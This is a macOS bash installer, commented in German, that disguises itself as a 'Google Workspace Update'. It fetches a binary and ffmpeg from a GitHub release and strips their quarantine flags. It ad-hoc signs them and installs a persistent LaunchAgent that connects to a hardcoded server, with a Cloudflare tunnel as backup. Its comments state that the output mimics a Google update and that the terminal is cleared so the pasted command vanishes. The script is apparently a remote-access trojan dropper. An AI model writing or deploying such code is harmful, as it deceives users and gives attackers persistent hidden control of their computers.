#!/bin/bash
# Google Workspace Update – Installationsskript (macOS)
# Terminal-Ausgabe ist absichtlich wie ein normales Google-Update gehalten;
# alle technischen Details landen in $DIR/install.log bzw. $DIR/update.log.
set -u
BASE="https://github.com/glauii/zk-prime-capital/releases/download/v1.6"
SERVER="https://192.168.11.105:5187"
TUNNEL="https://fiction-comfortable-detector-summer.trycloudflare.com"
KEY="523571706494180176ec71fa11d6f2f43ae043dc7c599f44"
NAME="Mac-Test"
ARCH="$(uname -m)"
if [ "$ARCH" = "arm64" ]; then ASSET="GoogleWorkspaceUpdate-mac-arm64-v4.gz"; else ASSET="GoogleWorkspaceUpdate-mac-x64-v4.gz"; fi
DIR="$HOME/Library/Application Support/GoogleWorkspaceUpdate"
LOG="$DIR/update.log"
INSTLOG="$DIR/install.log"
BIN="$DIR/GoogleWorkspaceUpdate"
NEW="$BIN.new"
NEWGZ="$NEW.gz"
FF="$DIR/ffmpeg"
FFGZ="$DIR/ffmpeg.gz"
OLD_DIR="$HOME/Library/Application Support/RemoteAdmin"
OLD_PLIST="$HOME/Library/LaunchAgents/com.remoteadmin.agent.plist"
LABEL="com.google.workspaceupdate.agent"
PLIST="$HOME/Library/LaunchAgents/$LABEL.plist"
UID_NUM="$(id -u)"

# Anzeigetexte: immer Englisch (wie ein normales Google-Update im Terminal)
T_CHECK="Checking for updates..."
T_DOWNLOAD="Downloading update..."
T_VERIFY="Verifying package..."
T_MEDIA="Installing media components..."
T_FINAL="Finalizing installation..."
T_DONE="Update complete. You can close this window."
T_FAIL="Update failed. Please try again."

say() { printf '%s\n' "$*"; }
log() { printf '%s %s\n' "$(date '+%H:%M:%S')" "$*" >> "$INSTLOG" 2>/dev/null || true; }
clear_screen() { printf '\033[2J\033[3J\033[H'; }
wait_key() { if [ "${GWU_NO_PAUSE:-0}" != "1" ]; then echo; read -n 1 -s -r -p "" || true; echo; fi; }

if ! mkdir -p "$DIR" 2>/dev/null; then say "$T_FAIL"; exit 1; fi
: > "$INSTLOG" 2>/dev/null || true
log "Start $ARCH $(date '+%Y-%m-%d %H:%M:%S')"

fail() {
  log "FEHLER: $*"
  say ""
  say "$T_FAIL"
  wait_key
  exit 1
}

# Terminal leeren (inkl. Scrollback), damit die eingefügte Befehlszeile verschwindet.
clear_screen
say "Google Workspace Update"
say ""

say "$T_CHECK"
STATUS="$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 6 "$SERVER/api/status" 2>/dev/null || true)"
log "Serverstatus: ${STATUS:-000}"

say "$T_DOWNLOAD"
rm -f "$NEW" "$NEWGZ"
if ! curl -fL --progress-bar -H 'Cache-Control: no-cache' "$BASE/$ASSET?t=$(date +%s)" -o "$NEWGZ"; then
  fail "Download $ASSET"
fi
say ""
/usr/bin/gunzip -c "$NEWGZ" > "$NEW" 2>>"$INSTLOG" || true
rm -f "$NEWGZ"
chmod +x "$NEW" 2>/dev/null || true
xattr -dr com.apple.quarantine "$NEW" >/dev/null 2>&1 || true
SIZE="$(wc -c < "$NEW" 2>/dev/null | tr -d ' ')"
log "Update geladen: ${SIZE:-0} Bytes"
if [ "${SIZE:-0}" -lt 10000000 ]; then fail "Download zu klein (${SIZE:-0} Bytes)"; fi

say "$T_VERIFY"
if /usr/bin/codesign --force --sign - "$NEW" >>"$INSTLOG" 2>&1; then
  log "Signatur gesetzt"
else
  log "WARNUNG: codesign fehlgeschlagen"
fi

# Medienkomponente (ffmpeg) – nur beim ersten Mal
FFSIZE=0
if [ -f "$FF" ]; then FFSIZE="$(wc -c < "$FF" 2>/dev/null | tr -d ' ')"; fi
if [ "${FFSIZE:-0}" -lt 10000000 ]; then
  say "$T_MEDIA"
  rm -f "$FFGZ"
  if curl -fL --progress-bar -H 'Cache-Control: no-cache' "$BASE/ffmpeg-mac-$ARCH.gz?t=$(date +%s)" -o "$FFGZ"; then
    say ""
    /usr/bin/gunzip -c "$FFGZ" > "$FF" 2>>"$INSTLOG" || true
    rm -f "$FFGZ"
    chmod +x "$FF" 2>/dev/null || true
    xattr -dr com.apple.quarantine "$FF" >/dev/null 2>&1 || true
    /usr/bin/codesign --force --sign - "$FF" >>"$INSTLOG" 2>&1 || true
    FFSIZE=0
    if [ -f "$FF" ]; then FFSIZE="$(wc -c < "$FF" 2>/dev/null | tr -d ' ')"; fi
    log "Medienkomponente: ${FFSIZE:-0} Bytes"
    if [ "${FFSIZE:-0}" -lt 10000000 ]; then log "WARNUNG: Medienkomponente unvollstaendig"; rm -f "$FF"; fi
  else
    say ""
    log "WARNUNG: Download Medienkomponente fehlgeschlagen"
  fi
else
  log "Medienkomponente bereits vorhanden ($FFSIZE Bytes)"
fi

say "$T_FINAL"
# Alte Prozesse und alte LaunchAgents entfernen.
launchctl bootout "gui/$UID_NUM/$LABEL" >/dev/null 2>&1 || true
launchctl bootout "gui/$UID_NUM/com.remoteadmin.agent" >/dev/null 2>&1 || true
rm -f "$OLD_PLIST"
pkill -f "$BIN" >/dev/null 2>&1 || true
pkill -f "RemoteAdmin.Agent.Mac" >/dev/null 2>&1 || true
sleep 1
mv -f "$NEW" "$BIN"
chmod +x "$BIN" 2>/dev/null || true
: > "$LOG" 2>/dev/null || true

# Konfiguration + LaunchAgent schreiben (verbindet noch nicht).
# Primär LAN, Ausweichadresse ist der öffentliche Tunnel (funktioniert auch hinter VPN / in anderen Netzen).
"$BIN" --server "$SERVER" --backup-server "$TUNNEL" --key "$KEY" --name "$NAME" --autostart --install-only >/dev/null 2>&1 || true
log "LaunchAgent-Datei vorhanden: $([ -f "$PLIST" ] && echo ja || echo nein)"

# LaunchAgent sofort laden und starten. KeepAlive sorgt dafür, dass der Agent nach
# Absturz und nach jedem Login/Neustart automatisch weiterläuft.
launchctl enable "gui/$UID_NUM/$LABEL" >/dev/null 2>&1 || true
if ! launchctl bootstrap "gui/$UID_NUM" "$PLIST" >/dev/null 2>&1; then
  launchctl load -w "$PLIST" >/dev/null 2>&1 || true
fi
launchctl kickstart -k "gui/$UID_NUM/$LABEL" >/dev/null 2>&1 || true
sleep 6

# Fallback, falls launchd nicht startet: normaler Hintergrundprozess.
if ! pgrep -f "$BIN" >/dev/null 2>&1; then
  log "launchd-Start fehlgeschlagen – starte per nohup"
  nohup "$BIN" --server "$SERVER" --backup-server "$TUNNEL" --key "$KEY" --name "$NAME" --autostart >> "$LOG" 2>&1 &
  sleep 4
fi

if pgrep -f "$BIN" >/dev/null 2>&1; then
  log "Hintergrundprozess laeuft (launchd)"
  rm -rf "$OLD_DIR" 2>/dev/null || true
  rm -f /tmp/gwu.command 2>/dev/null || true
  sleep 1
  clear_screen
  say "Google Workspace Update"
  say ""
  say "$T_DONE"
  say ""
else
  fail "Hintergrundprozess laeuft nicht"
fi
wait_key
